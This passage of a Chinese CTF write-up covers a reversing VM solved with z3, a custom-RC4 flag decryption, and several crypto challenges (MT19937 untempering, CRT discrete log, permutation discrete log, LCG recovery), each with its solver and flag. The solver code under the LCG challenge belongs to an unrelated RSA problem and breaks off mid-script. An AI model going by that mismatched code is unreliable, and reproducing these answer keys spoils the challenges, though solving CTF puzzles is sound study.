-1419175576: (1, 46, 39), -1410797124: (5, 42, 7), -1410795080: (2, 15, 211), -1368895028: (2, 27, 199), -1368892984: (2, 38, 237), -1360416484: (4, 39, 5), -1360414440: (204, 4, 12), -1352036052: (4, 4, 5), -1352034008: (204, 21, 20), -1343720964: (3, 25, 231), -1343718920: (4, 15, 2), -1302015093: (3, 22, 84), -1302013041: (3, 13, 161), -1293601957: (2, 12, 27), -1293599905: (5, 14, 4), -1285221525: (3, 5, 124), -1285219473: (5, 0, 5), -1276841029: (2, 28, 16), -1276838977: (204, 42, 58), -1234938933: (204, 38, 93), -1234936881: (204, 27, 229), -1226460389: (5, 7, 6), -1226458337: (4, 20, 4), -1218079957: (5, 32, 4), -1218077905: (4, 6, 3), -1209764869: (204, 15, 137), -1209762817: (204, 25, 159), -1038342243: (5, 20, 6), -1038340199: (204, 17, 49), -1029847219: (3, 36, 114), -1029845175: (5, 40, 4), -1021450371: (1, 11, 109), -1021448327: (3, 27, 168), -1013184595: (3, 39, 202), -1013182551: (2, 35, 74), -971200547: (204, 9, 81), -971198503: (204, 31, 58), -962771187: (3, 33, 126), -962769143: (2, 34, 172), -954374339: (2, 34, 197), -954372295: (4, 36, 7), -636476006: (3, 17, 231), -636473954: (4, 6, 5), -627980982: (3, 42, 93), -627978930: (1, 10, 38), -619584134: (5, 7, 4), -619582082: (5, 32, 2), -611318358: (3, 27, 118), -611316306: (4, 5, 7), -569334310: (2, 31, 83), -569332258: (5, 9, 3), -560904950: (204, 3, 89), -560902898: (1, 25, 79), -552508102: (4, 44, 6), -552506050: (204, 10, 161), -368533100: (2, 2, 179), -368531056: (2, 22, 160), -360103612: (5, 2, 5), -360101568: (5, 34, 2), -351706764: (5, 43, 1), -351704720: (3, 35, 4), -343375452: (5, 47, 6), -343373408: (1, 6, 12), -301456940: (5, 18, 7), -301454896: (204, 23, 205), -292962044: (204, 36, 150), -292960000: (5, 33, 7), -284565196: (204, 35, 219), -284563152: (4, 28, 2), -276299292: (2, 45, 88), -276297248: (1, 0, 54), -234577005: (1, 15, 192), -234574953: (4, 35, 5), -226147517: (2, 4, 198), -226145465: (2, 4, 205), -217750669: (4, 35, 5), -217748617: (5, 26, 5), -209419357: (5, 8, 4), -209417305: (1, 15, 181), -167500845: (1, 9, 147), -167498793: (204, 18, 215), -159005949: (4, 23, 5), -159003897: (5, 16, 2), -150609101: (4, 26, 5), -150607049: (5, 31, 2), -142343197: (204, 0, 59), -142341145: (204, 45, 120)}
57
58    instruction_list = []
59    i = 0
60    while True:
61        rand_val = random_gen(i)
62        op, idx, param = instructions_map[rand_val]
63        param &= 0xFF
64        if op == -1: break
65        instruction_list.append((op, idx, param))
66        i += 1
67
68    solver = Solver()
69
70    # Define 48 unknown 8-bit variables for the initial encrypted data
71    initial_data = [BitVec(f'd_{i}', 8) for i in range(48)]
72    # Create a working copy for symbolic execution
73    current_data = list(initial_data)
74
75    # Execute the VM symbolically in FORWARD order
76    for op, idx, param in instruction_list:
77        p = BitVecVal(param, 8)
78
79        if op == 1: # ADD
80            current_data[idx] += p
81        elif op == 2: # SUB
82            current_data[idx] -= p
83        elif op == 3: # XOR
84            current_data[idx] ^= p
85        elif op == 4: # ROL
86            current_data[idx] = RotateLeft(current_data[idx], param)
87        elif op == 5: # ROR
88            current_data[idx] = RotateRight(current_data[idx], param)
89        elif op == 204: # CHECK
90            # add a constraint
91            solver.add(current_data[idx] == p)
92
93    # Check for a satisfying model
94    if solver.check() == sat:
95        model = solver.model()
96        result_bytes = bytearray(48)
97        for i in range(48):
98            result_bytes[i] = model[initial_data[i]].as_long()
99
100        encrypted_data = bytes(result_bytes)
101        print(f"[*] Found Encrypted Data (hex): {encrypted_data.hex()}")
102        return encrypted_data
103    else:
104        print("[-] Encrypted data not found.")
105        return None
106
107def decrypt_rc4(ciphertext, key):
108    box = [(255 - i) ^ 0x83 for i in range(256)]
109    x = 0
110    for j in range(256):
111        x = (x + box[j] + key[(j + 72) % len(key)]) % 256
112        box[j], box[x] = box[x], box[j]
113    x = 0
114    y = 0
115    plaintext = bytearray()
116    for cipher_byte in ciphertext:
117        x = (x + 3) % 256
118        y = (y - box[x]) & 0xFF
119        box[x], box[y] = box[y], box[x]
120        index = (box[x] ^ box[y]) % 256
121        keystream_byte = box[index]
122        decrypted_byte = ((cipher_byte ^ 0x77) - keystream_byte) & 0xFF
123        plaintext.append(decrypted_byte)
124    return bytes(plaintext)
125
126if __name__ == "__main__":
127    key = solve_KeyChecker()
128    if key:
129        encrypted_data = solve_FlagChecker()
130        if encrypted_data:
131            flag = decrypt_rc4(encrypted_data, key)
132            print(f"[*] Flag: {flag.decode('utf-8')}")
```

#### FLAG

flag

```
🚩flag{4r3_y0U_g0oD_a7_j4vA?I'm_V3rY_Go0d_47_JvaV}
```

# 挑战题

### [Cry]随机数之旅2

#### Challenge

> mt19.937，哇哦。

python

```python
1def _int32(x):
2    return int(0xFFFFFFFF & x)
3
4class MT19_937:
5    def __init__(self, seed):
6        self.mt = [0] * 114
7        self.mt[0] = seed
8        self.mti = 0
9        for i in range(1, 114):
10            self.mt[i] = _int32(1145141919 * (self.mt[i - 1] ^ self.mt[i - 1] >> 30) + i)
11
12
13    def extract_number(self):
14        if self.mti == 0:
15            self.twist()
16
17        y = self.mt[self.mti]
18        y = y ^ y >> 11
19        y = y ^ y << 7 & 0x0d000721
20        self.mti = (self.mti + 1) % 114
21        return _int32(y)
22
23
24    def twist(self):
25        for i in range(0, 114):
26            y = _int32((self.mt[i] & 0x90000000) + (self.mt[(i + 1) % 114] & 0x8fffffff))
27            self.mt[i] = (y >> 1) ^ self.mt[(i + 66) % 114]
28
29            if y % 2 != 0:
30                self.mt[i] = self.mt[i] ^ 0x0d000721
31
32import uuid
33import random
34from Crypto.Util.number import bytes_to_long
35
36flag="flag{"+str(uuid.uuid4())+"}"
37m=bytes_to_long(flag.encode())
38
39task=MT19_937(random.randint(1,2**64))
40hint=[task.extract_number() for _ in range(114)]
41
42key=[task.extract_number() for _ in range(11)]
43x=1
44for i in key:
45    x*=i
46
47print(hint)
48print(m^x)
49
50"""
51[3087640461, 3390259250, 1438539830, 4233208353, 2167538746, 1799697423, 3269225280, 2288778833, 1085937367, 1944378284, 2700010619, 2059866475, 842139295, 2499615956, 546930396, 4218265097, 3782950633, 2176357850, 1313899063, 3431271261, 3939859540, 3402881241, 1858715039, 2719031679, 240548369, 285783730, 2626727253, 2929465001, 2446734965, 836047189, 867017221, 1818925543, 596378287, 395385566, 750647916, 3206204309, 2461646206, 2542870230, 2767124444, 1348627486, 2195449698, 1224650582, 672493933, 3766509405, 1446227046, 2643731109, 253013460, 3353090231, 4212486318, 2194454687, 467889179, 3178101384, 3478152799, 537984157, 2160482478, 2342101721, 1323208079, 1010888095, 4025143040, 970426479, 2024955565, 2539264131, 780427764, 4281975102, 2857652878, 3406208921, 1095856384, 2222682088, 2847893594, 3314746929, 562358156, 3828827999, 4199395, 1352113622, 2621402776, 3890169856, 3730475625, 1030082319, 2075118377, 703958339, 1632454424, 276576599, 786425749, 4236610533, 3516595401, 2675707905, 2740105150, 307753552, 3259978575, 44168116, 805033307, 2780974107, 1365320807, 2440115715, 1085336234, 3465576825, 4059143168, 2347457546, 501704091, 3190136496, 2224101972, 662764619, 2379322764, 2212857876, 158560917, 2071270518, 2884996935, 922217317, 914808686, 3647075295, 1766841987, 2999527721, 3867097498, 3305696126]
52174279382333440272527169405563126775575894462244164992062996670946512594329265894481264929021062073725
53
54"""
```

#### Solution

1. **理解目标**：脚本的目标是恢复 `flag`，`flag` 被编码为一个长整数 `m`，然后与一个密钥 `x` 进行异或（XOR）操作，我们得到了异或后的结果 `m^x` 和一个 `hint` 列表
2. **分析PRNG（伪随机数生成器）**: 脚本使用了一个名为 `MT19_937` 的类，这很明显是基于著名的 Mersenne Twister (MT19937) 算法的变种

   - **状态大小**: 它的内部状态 `self.mt` 是一个长度为 114 的列表，标准 MT19937 的状态大小为 624
   - **混淆**: `extract_number` 方法从内部状态中取出一个数字，并对其进行一系列的位移和异或操作，这是标准的 Mersenne Twister 操作，但使用的常量和操作（`y = y ^ y << 7 & 0x0d000721`）是自定义的
   - **扭曲**: `twist` 方法用于在状态用完时生成新的状态，这个过程也是 MT 算法的核心，它使用了自定义的参数（如 `(i + 66) % 114` 和魔数 `0x0d000721`）
3. **找到突破口**:

   - 我们得到了一个 `hint` 列表，其长度为 114，正好等于 PRNG 的内部状态大小
   - `hint` 中的每一个数字都是从 PRNG 的内部状态 `mt[i]` 经过 `extract_number` 中的 tempering 操作后得到的
   - 如果我们能逆转这个 tempering 操作，我们就可以从 `hint` 恢复出 PRNG 在某个时刻的完整内部状态 `mt`
4. **逆转Tempering操作**:

   - `extract_number` 中的 tempering 过程如下：
     1. `y = y ^ (y >> 11)`
     2. `y = y ^ ((y << 7) & 0x0d000721)`
   - 我们需要按相反的顺序逆转这两个操作
   - **逆转操作2**: `z = y ^ ((y << 7) & 0x0d000721)`。这是一个 `z = y ^ (f(y))` 形式的操作。由于 `y << 7`，`y` 的低7位没有受到影响，直接传递给了 `z`。我们可以利用这一点，从低位到高位，逐步恢复出原始的 `y`。
   - **逆转操作1**: `z = y ^ (y >> 11)`。这是一个更常见的 MT tempering 操作。`y` 的高11位直接传递给了 `z`。我们可以从高位到低位，逐步恢复出原始的 `y`。
5. **重建状态并预测未来**:

   - 通过对 `hint` 列表中的每个数字执行 “untemper” 操作，我们可以得到 PRNG 的完整内部状态 `mt` 数组。
   - 一旦我们有了这个状态，我们就可以创建一个新的 `MT19_937` 实例，并将它的内部状态设置为我们恢复的状态。
   - 现在我们有了一个与原始 `task` 对象状态完全同步的 PRNG，我们可以调用它的 `extract_number` 方法来生成与原始脚本完全相同的后续随机数。
   - 调用它 11 次来生成 `key` 列表。
6. **计算密钥并解密**:

   - 根据原始脚本计算 `x`，即 `key` 列表中所有数字的乘积
   - 我们有了 `x` 和 `m^x`，只需将它们再次异或即可得到 `m`： `m = (m^x) ^ x`
   - 最后，将长整数 `m` 转换回字节串即可得到 `flag`

python

```python
1from Crypto.Util.number import long_to_bytes
2
3def _int32(x):
4    return int(0xFFFFFFFF & x)
5
6class MT19_937:
7    def __init__(self, seed):
8        self.mt = [0] * 114
9        self.mt[0] = seed
10        self.mti = 0
11        for i in range(1, 114):
12            self.mt[i] = _int32(1145141919 * (self.mt[i - 1] ^ self.mt[i - 1] >> 30) + i)
13
14    def extract_number(self):
15        if self.mti == 0:
16            self.twist()
17
18        y = self.mt[self.mti]
19        y = y ^ y >> 11
20        y = y ^ y << 7 & 0x0d000721
21        self.mti = (self.mti + 1) % 114
22        return _int32(y)
23
24    def twist(self):
25        for i in range(0, 114):
26            y = _int32((self.mt[i] & 0x90000000) + (self.mt[(i + 1) % 114] & 0x8fffffff))
27            self.mt[i] = (y >> 1) ^ self.mt[(i + 66) % 114]
28
29            if y % 2 != 0:
30                self.mt[i] = self.mt[i] ^ 0x0d000721
31
32def untemper(y):
33    """
34    逆转extract_number中的tempering操作
35    """
36    # 逆转: y = y ^ (y << 7 & 0x0d000721)
37    # 我们从低位到高位逐位恢复
38    y_prime = 0
39    for i in range(32):
40        # 计算 y' << 7 & M 对当前位的影响
41        shifted_y_prime_bit = (y_prime >> (i - 7)) & 1 if i >= 7 else 0
42        mask_bit = (0x0d000721 >> i) & 1
43        xor_term_bit = shifted_y_prime_bit & mask_bit
44
45        # 恢复 y' 的当前位
46        y_bit = (y >> i) & 1
47        y_prime_bit = y_bit ^ xor_term_bit
48        y_prime |= (y_prime_bit << i)
49
50    # 逆转: y = y ^ (y >> 11)
51    # 从高位到低位逐位恢复
52    y_final = 0
53    for i in range(31, -1, -1):
54        # 计算 y >> 11 对当前位的影响
55        shifted_y_final_bit = (y_final >> (i + 11)) & 1 if i + 11 < 32 else 0
56
57        # 恢复 y_final 的当前位
58        y_prime_bit = (y_prime >> i) & 1
59        y_final_bit = y_prime_bit ^ shifted_y_final_bit
60        y_final |= (y_final_bit << i)
61
62    return _int32(y_final)
63
64hint = ...
65encrypted_m = ...
66
67# 1. 从hint恢复PRNG的内部状态
68recovered_state = [untemper(h) for h in hint]
69
70# 2. 创建一个新的PRNG实例，并用恢复的状态覆盖它
71solver_rng = MT19_937(seed=1)
72solver_rng.mt = recovered_state
73solver_rng.mti = 0 # 原始脚本生成hint后，mti会回到0
74
75# 3. 生成密钥
76key = [solver_rng.extract_number() for _ in range(11)]
77
78# 4. 计算x
79x = 1
80for i in key:
81    x *= i
82
83# 5. 解密得到m
84m = encrypted_m ^ x
85
86# 6. 将m转换回flag
87flag = long_to_bytes(m)
88print(flag.decode())
```

#### FLAG

flag

```
🚩flag{e9ef408f-feef-4732-b6d0-77d9813b8f9c}
```

### [Cry]DLP

#### Challenge

> 用好题目和工具，解决这个离散对数问题吧

python

```python
1from Crypto.Util.number import *
2from math import prod
3from sympy.ntheory.modular import crt
4
5
6def prime_factors(n):# 一个工具函数，用于简单试除分解
7    res, d = [], 2
8    while d * d <= n:
9        while n % d == 0:
10            res.append(d)
11            n //= d
12        d += 1 if d == 2 else 2
13    if n > 1: res.append(n)
14    return res
15
16
17def find_primitive_root(p):# 找模 p 的原根，什么是原根呢？去学习一下叭
18    phi = p - 1
19    facs = set(prime_factors(phi))#这里用到了工具函数
20    for g in range(2, p):
21        if all(pow(g, phi // q, p) != 1 for q in facs):
22            return g
23
24def gen_dlp_with_flag(k, bit, flag):
25    primes, gens = [], []
26    for _ in range(k):
27        p = getPrime(bit)
28        primes.append(p)
29        gens.append(find_primitive_root(p))
30    N = prod(primes)
31
32    x = bytes_to_long(flag.encode())
33
34    ys = [pow(gens[i], x, primes[i]) for i in range(k)]
35
36    y, _ = crt(primes, ys)#  这行代码怎么感觉有点眼熟？
37
38    print("N =", N)
39    print("y =", y)
40
41gen_dlp_with_flag(16, 32,"flag{?????????????????}")# bit=32? 好像不大诶
42
43"""
44N = 309188900849282292730996572442105319804517021637303572285568169372827724672013943204807085606291832819055916540180210625660012888515667353984324438526947
45y = 260785984269183342143040042876301128691169473526814133757612160538721419207138445246818874092343133346101040420148945804080352598475162932165207050154918
46"""
```

#### Solution

**1. 问题分析**

题目 `gen_dlp_with_flag` 的执行流程如下：

1. **生成素数和原根**:

   - 生成了 `k=16` 个 32-bit 的素数 `p_i`
   - 对于每个素数 `p_i`，找到了其最小的原根 `g_i`
2. **加密 Flag**:

   - 将 `flag` 字符串转换为一个大整数 `x`
   - 对于每一对 `(p_i, g_i)`，计算了 `y_i = g_i^x mod p_i`，这本质上是 16 个独立的离散对数问题
3. **合并结果**:

   - 使用中国剩余定理（CRT）将这 16 个 `y_i` 合并成一个唯一的解 `y` (模 `N = p_0 * p_1 * ... * p_{15}`）
   - `y` 满足以下 congruence system：
     - `y ≡ y_0 (mod p_0)`
     - `y ≡ y_1 (mod p_1)`
     - …
     - `y ≡ y_{15} (mod p_{15})`
4. **输出**:

   - 最后脚本输出 `N` 和 `y`

**2. 解题思路**

我们的目标是根据给定的 `N` 和 `y` 来反推出 `x`，然后将 `x` 转换回 `flag` 字符串：

1. **分解 N**:

   - `N` 是 16 个 32-bit 素数的乘积。32-bit 的数非常小（最大约为 4 * 10^9），因此分解 `N` 是一件很容易的事情。我们可以在线工具 factordb.com 分解 `N`，得到所有的 `p_i`。
2. **恢复 `y_i`**:

   - 根据中国剩余定理的性质，我们知道 `y ≡ y_i (mod p_i)`。因此对于我们分解出的每一个 `p_i`，我们可以通过 `y_i = y % p_i` 来计算出对应的 `y_i`。
3. **恢复 `g_i`**:

   - 题目中的 `find_primitive_root` 函数是确定性的，它总是返回模 `p` 的最小原根，因此我们可以对分解出的每个 `p_i` 运行完全相同的 `find_primitive_root` 函数，从而得到与加密时完全相同的 `g_i`。
4. **解决离散对数问题 (DLP)**:

   - 现在，对于每一组 `(p_i, g_i, y_i)`，我们都有一个离散对数问题：求解 `x` 使得 `g_i^x ≡ y_i (mod p_i)`。
   - 由于 `p_i` 是 32-bit 的小素数，解决这个 DLP 非常快。我们可以使用 SymPy 库中的 `discrete_log` 函数，或者Pohlig-Hellman算法，甚至是暴力搜索。
   - 解出 `x` 之后需要注意解是在模 `phi(p_i) = p_i - 1` 的意义下的，也就是说我们得到的是一系列关于 `x` 的同余方程：`x ≡ x_i (mod p_i - 1)`。
5. **再次使用 CRT**:

   - 我们现在有了一个新的同余方程组：
     - `x ≡ x_0 (mod p_0 - 1)`
     - `x ≡ x_1 (mod p_1 - 1)`
     - …
     - `x ≡ x_{15} (mod p_{15} - 1)`
   - 这里的模数是 `p_i - 1`，它们很可能不是互素的。
   - 使用 `crt` 解决这个方程组我们就能得到唯一的 `x`（模这些 `p_i-1` 的最小公倍数）。
6. **恢复 Flag**:

   - 最后，将解出的整数 `x` 使用 `long_to_bytes` 函数转换回字节串，即可得到 flag。

python

```python
1from Crypto.Util.number import long_to_bytes
2from sympy.ntheory.modular import crt
3from sympy.ntheory import discrete_log
4
5def prime_factors(n):
6    res, d = [], 2
7    while d * d <= n:
8        while n % d == 0:
9            res.append(d)
10            n //= d
11        d += 1 if d == 2 else 2
12    if n > 1: res.append(n)
13    return res
14
15def find_primitive_root(p):
16    phi = p - 1
17    facs = set(prime_factors(phi))
18    for g in range(2, p):
19        if all(pow(g, phi // q, p) != 1 for q in facs):
20            return g
21
22N = 309188900849282292730996572442105319804517021637303572285568169372827724672013943204807085606291832819055916540180210625660012888515667353984324438526947
23y = 260785984269183342143040042876301128691169473526814133757612160538721419207138445246818874092343133346101040420148945804080352598475162932165207050154918
24
25# 2. 直接使用从 factordb 得到的素数因子
26primes = [
27    2481237547,
28    2487508979,
29    2557860853,
30    2837710741,
31    3293759039,
32    3442901711,
33    3447513169,
34    3464552989,
35    3558226703,
36    3581088491,
37    3693733493,
38    3733635179,
39    3873215351,
40    4114877281,
41    4256756369,
42    4273885003
43]
44
45remainders = [] # 用来存储每个 DLP 的解 x_i
46moduli = []     # 用来存储每个同余方程的模 p_i - 1
47
48for p in primes:
49    # 恢复 y_i
50    y_i = y % p
51
52    # 恢复 g_i
53    g_i = find_primitive_root(p)
54
55    # 解决离散对数问题 g_i^x ≡ y_i (mod p_i)
56    # 解是模 p_i - 1 的
57    x_i = discrete_log(p, y_i, g_i)
58
59    remainders.append(x_i)
60    moduli.append(p - 1)
61
62# 使用中国剩余定理求解同余方程组
63x, _ = crt(moduli, remainders)
64
65flag = long_to_bytes(int(x))
66print(flag.decode())
```

#### FLAG

flag

```
🚩flag{D0_y0u_lik3_4i5cr3te_1og@rit6m?}
```

### [Cry]置换DLP

#### Challenge

> 给定对称群S_n和其两个元素（也就是置换）g,h，求x满足g自己复合x次得到h。 例： 输出： S_3 (1 2 3 ) (1 3 2) 输入： 2 因为： (1 2 3 )(1 2 3 )=(1 3 2)=(1 2 3)^2

#### Solution

这个问题的核心是计算 `g` 的幂，直到找到 `h`。这是一个典型的“Meet-in-the-middle”或“Baby-step giant-step”算法可以优化的场景，但对于CTF中常见的 `n`（通常不会太大），直接的暴力搜索（迭代计算 `g^x`）是最高效且最容易实现的。

1. **表示置换**: 使用一个字典来表示一个置换。例如，在 S_7 中，置换 `(1 5) (2 6)` 意味着 `1->5`, `5->1`, `2->6`, `6->2`，其他数字不变。我们可以用字典 `{1:5, 2:6, 3:3, 4:4, 5:1, 6:2, 7:7}` 来表示。
2. **解析输入**: 写一个函数，将字符串 `"(1 5) (2 6) (3 4 7)"` 解析成我们内部的字典表示。
3. **置换复合 (乘法)**: 实现两个置换的复合操作。如果 `p1` 和 `p2` 是两个置換，那么复合 `p1 * p2` 作用于 `i` 的结果是 `p1(p2(i))`。
4. **计算阶 (Order)**: 一个置换 `g` 的阶 `ord(g)` 是使得 `g^k` 等于单位置换（所有元素不变）的最小正整数 `k`。`ord(g)` 是 `g` 的所有不相交循环的长度的最小公倍数 (LCM)。这是我们搜索 `x` 的上限。
5. **迭代搜索**:
   - 从 `x = 0` 开始，计算 `g^0` (单位置换)。
   - 循环计算 `g^1, g^2, g^3, ...` 直到 `g^{ord(g)-1}`。
   - 在每一步，检查当前的 `g^x` 是否等于 `h`。
   - 如果找到匹配，`x` 就是答案。
   - 如果循环结束仍未找到，则说明 `h` 不在 `g` 生成的循环子群中，无解。

python

```python
1import re
2import math
3from functools import reduce
4
5def gcd(a, b):
6    """计算最大公约数"""
7    return math.gcd(a, b)
8
9def lcm(a, b):
10    """计算最小公倍数"""
11    if a == 0 or b == 0:
12        return 0
13    return abs(a * b) // gcd(a, b)
14
15def lcm_list(numbers):
16    """计算一个列表的最小公倍数"""
17    return reduce(lcm, numbers)
18
19class Permutation:
20    def __init__(self, n: int, cycles_str: str = ""):
21        """
22        根据 S_n 和轮换表示法字符串初始化置换
23        :param n: 对称群 S_n 的 n
24        :param cycles_str: 轮换表示法字符串, e.g., "(1 5) (2 6)"
25        """
26        self.n = n
27        # 初始化为单位置换: i -> i
28        self.mapping = {i: i for i in range(1, n + 1)}
29        self._parse_cycles(cycles_str)
30
31    def _parse_cycles(self, cycles_str: str):
32        """从字符串解析轮换并更新映射"""
33        if not cycles_str:
34            return
35        # 使用正则表达式找到所有括号内的内容
36        cycles = re.findall(r'\((.*?)\)', cycles_str)
37        for cycle_content in cycles:
38            nums = [int(x) for x in cycle_content.strip().split()]
39            if len(nums) > 1:
40                # e.g., (3 4 7) means 3->4, 4->7, 7->3
41                for i in range(len(nums) - 1):
42                    self.mapping[nums[i]] = nums[i+1]
43                self.mapping[nums[-1]] = nums[0]
44
45    def __mul__(self, other):
46        """
47        置换的复合 (p1 * p2)(i) = p1(p2(i))
48        """
49        if self.n != other.n:
50            raise ValueError("Permutations must be from the same symmetric group S_n")
51
52        new_mapping = {i: self.mapping[other.mapping[i]] for i in range(1, self.n + 1)}
53
54        # 创建一个新的Permutation对象返回
55        new_perm = Permutation(self.n)
56        new_perm.mapping = new_mapping
57        return new_perm
58
59    def __pow__(self, k: int):
60        """计算置换的幂 g^k"""
61        if k < 0:
62            raise ValueError("Power must be a non-negative integer")
63        if k == 0:
64            return Permutation(self.n) # 返回单位置换
65
66        res = self
67        for _ in range(k - 1):
68            res = res * self
69        return res
70
71    def __eq__(self, other):
72        """判断两个置换是否相等"""
73        return self.n == other.n and self.mapping == other.mapping
74
75    def __str__(self):
76        """返回置换的映射表示，方便调试"""
77        return str(self.mapping)
78
79    def get_order(self) -> int:
80        """
81        计算置换的阶 (order)
82        阶是所有不相交循环长度的最小公倍数
83        """
84        visited = set()
85        cycle_lengths = []
86        for i in range(1, self.n + 1):
87            if i not in visited:
88                # 发现一个新的循环
89                current_cycle_len = 0
90                j = i
91                while j not in visited:
92                    visited.add(j)
93                    j = self.mapping[j]
94                    current_cycle_len += 1
95
96                if current_cycle_len > 1:
97                    cycle_lengths.append(current_cycle_len)
98
99        if not cycle_lengths:
100            return 1 # 单位元
101
102        return lcm_list(cycle_lengths)
103
104def solve_permutation_dlp(n, g_str, h_str):
105    """
106    解决置换离散对数问题 g^x = h
107    """
108    g = Permutation(n, g_str)
109    h = Permutation(n, h_str)
110
111    # 计算 g 的阶，作为搜索的上界
112    g_order = g.get_order()
113
114    # current_g_power 初始化为 g^0 (单位元)
115    current_g_power = Permutation(n)
116
117    for x in range(g_order):
118        # 检查 g^x 是否等于 h
119        if current_g_power == h:
120            return x
121
122        # 计算下一个幂: g^(x+1) = g^x * g
123        current_g_power = current_g_power * g
124
125    # 如果循环结束还没找到，则无解
126    return "no"
127
128if __name__ == "__main__":
129    n1 = 10
130    g1_str = "(1 7 10 2 5) (3 6) (4 8)"
131    h1_str = "(1 7 10 2 5)"
132
133    print(solve_permutation_dlp(n1, g1_str, h1_str))
```

text

```
1=== Permutation Discrete Log Challenge ===
2Find x such that g^x = h (0 <= x < ord(g)), or print 'no' if no solution.
35 rounds total. One round has no solution.
4
5Round 1/5
6S_5
7(1 3 4 5 2)    (1 5 3 2 4)
8Your answer: 3
9Correct!
10
11Round 2/5
12S_11
13(1 4 8 6 11 5) (2 9 10) (3 7)    (1 6 2 4 10 5 7) (3 8 9)
14Your answer: no
15Correct!
16
17Round 3/5
18S_11
19(1 4) (2 3) (5 11 10) (6 7 9 8)    (1 4) (2 3) (5 10 11) (6 8 9 7)
20Your answer: 11
21Correct!
22
23Round 4/5
24S_12
25(1 5 10 12 3 11 7 6 8) (2 9)    (1 3 8 12 6 10 7 5 11)
26Your answer: 4
27Correct!
28
29Round 5/5
30S_10
31(1 7 10 2 5) (3 6) (4 8)    (1 7 10 2 5)
32Your answer: 6
33Correct!
34
35Congratulations! Your flag: flag{D15cR3t3_lo94R1tHM__8Ut_1n_p3RmuT4T1on_9rOUp2__1t_c3RT41nlY_WO'Nt_83_D1fF1cuLt_4_U!}
```

#### FLAG

flag

```
🚩flag{D15cR3t3_lo94R1tHM__8Ut_1n_p3RmuT4T1on_9rOUp2__1t_c3RT41nlY_WO'Nt_83_D1fF1cuLt_4_U!}
```

### [Cry]随机数之旅1.3

#### Challenge

> 最旧最冷配置

python

```python
1import uuid
2from Crypto.Util.number import *
3import random
4
5flag="flag{"+str(uuid.uuid4())+"}"
6m=bytes_to_long(flag.encode())
7
8p=getPrime(m.bit_length()+3)
9a=getPrime(p.bit_length())
10
11print("p=",p)
12
13hint=[random.randint(1,p-1),]
14
15for i in range(10):
16    hint.append((a*hint[-1]+m)%p)
17
18print(hint)
19
20"""
21p= 478475545597700801137542329947268027178596565166277501475984783168264336204134464479893480035711325623
22[249919247565764496968024420668100990050724930264873012553221627994767139138419916559737152956192938786, 341098538517870638403021803297435486563954299904421591195678329627022088404800269966659959073623486227, 20018219100052262465673657639106096626775270934552714906385093540517665089433306304783945869390965352, 477110987927537932362183022083084081803652185884243696031637228688890267574215943741789667631285188517, 316109317526042308856009312339591028959770431193022541894694590723163440242617594274841279773268292931, 288838512929949193288464156452590499193348618769922838206940876596503314942400180385295933551444987426, 181266945000896484248052902194760405660042158622313374086868842724033187572461235292532472052806294610, 363891817161955280083221864938995130581363107122643810787521989924285652140760869565757181912307151144, 176158258425616548246181359314308658522975855113878838400631572536985398273419876407488652665740506588, 226304243444318985869957901105733987782986057182483943969163921743774283862329285859875298207849486395, 235563126973016483026307105002236457145848856279569924823679216801904771557144382780782533443602319128]
23
24"""
```

#### Solution

题目用 LCG 算法来隐藏信息，LCG 的基本形式是：

`X_{n+1} = (a * X_n + c) % m`

在题目中：

- `X_n` 对应 `hint` 列表中的前一个元素 `hint[-1]`
- `a` 是一个未知的素数
- `c` 是我们想要恢复的明文 `m` (flag 的整数形式)
- `m` (模数) 是一个大素数 `p`

所以，`hint` 列表的生成规则是 `hint[i] = (a * hint[i-1] + m) % p`

脚本输出了素数 `p` 和整个 `hint` 列表，列表中有 11 个元素 (`hint[0]` 到 `hint[10]`)，我们拥有足够的信息来解出未知的 `a` 和 `m`

我们有两个未知数（`a` 和 `m`），只需要建立一个包含这两个未知数的方程组即可求解

从 `hint` 列表中取出连续的三项（例如 `hint[0]`, `hint[1]`, `hint[2]`），根据生成规则可以列出以下两个方程：

1. `hint[1] = (a * hint[0] + m) % p`
2. `hint[2] = (a * hint[1] + m) % p`

这是一个模 `p` 意义下的二元一次方程组，可以通过消元法求解

**第一步：消去 `m`**

将方程2减去方程1：
`(hint[2] - hint[1]) = (a * hint[1] + m) - (a * hint[0] + m) (mod p)`
`(hint[2] - hint[1]) = a * hint[1] - a * hint[0] (mod p)`
`(hint[2] - hint[1]) = a * (hint[1] - hint[0]) (mod p)`

**第二步：求解 `a`**

将 `(hint[1] - hint[0])` 除到等式左边：
`a = (hint[2] - hint[1]) * inverse(hint[1] - hint[0], p) (mod p)`

这里的 `inverse(x, p)` 是求 `x` 在模 `p` 意义下的逆元。

**第三步：求解 `m`**

计算出 `a` 就可以把它代入第一个方程求解 `m`：
`hint[1] = (a * hint[0] + m) (mod p)`
`m = (hint[1] - a * hint[0]) (mod p)`

python

```python
1from Crypto.Util.number import *
2import math
3
4# ========================= 请在此处粘贴所有参数 =========================
5
6# --- par1 输出 ---
7list = ...
8n1 = ...
9c1 = ...
10
11# --- par2 输出 ---
12n2 = ...
13hint1 = ...
14hint2 = ...
15hint3 = ...
16c2 = ...
17
18# ========================================================================
19
20# 公共指数
21e = 65537
22
23# ========================= Part 1: 解密 m1 =========================
24
25print("[*] 开始解密 Part 1...")
26
27# 从 n1 和素数列表 list 中恢复每个素数的指数
28factors = {}
29temp_n1 = n1
30for p in list:
31    if p == 0: continue # 防止列表未填充时出错
32    count = 0
33    while temp_n1 % p == 0:
34        temp_n1 //= p
35        count += 1
36    factors[p] = count
37
38print(f"    成功从 n1 中分解出素数及其指数: {factors}")
39
40# 计算 phi(n1)
41# phi(p^k) = p^(k-1) * (p-1)
42phi_n1 = 1
43for p, t in factors.items():
44    phi_n1 *= (p**(t-1) * (p-1))
45
46# 计算私钥 d1
47d1 = inverse(e, phi_n1)
48
49# 解密 m1
50m1 = pow(c1, d1, n1)
51flag1 = long_to_bytes(m1)
52
53print(f"[*] Part 1 解密成功!")
54print(f"    flag_part1 = {flag1.decode()}")
55print("-" * 50)
56
57
58# ========================= Part 2: 解密 m2 =========================
59
60print("[*] 开始解密 Part 2...")
61
62# 利用 hint2 和 c2 求出 r2
63# 因为 hint2 ≡ m (mod r2), c2 ≡ m^e (mod r2)
64# 所以 c2 - hint2^e ≡ 0 (mod r2)
65# 因此 r2 是 gcd(c2 - pow(hint2, e, n2), n2) 的一个因子（在此题中就是r2本身）
66temp_val = (c2 - pow(hint2, e, n2)) % n2
67r2 = GCD(temp_val, n2)
68
69# 计算 p2*q2
70p2q2 = n2 // r2
71
72# 利用 hint3 = p2+q2 和 p2q2 来求解 p2, q2
73# 解一元二次方程 x^2 - (p2+q2)x + p2q2 = 0
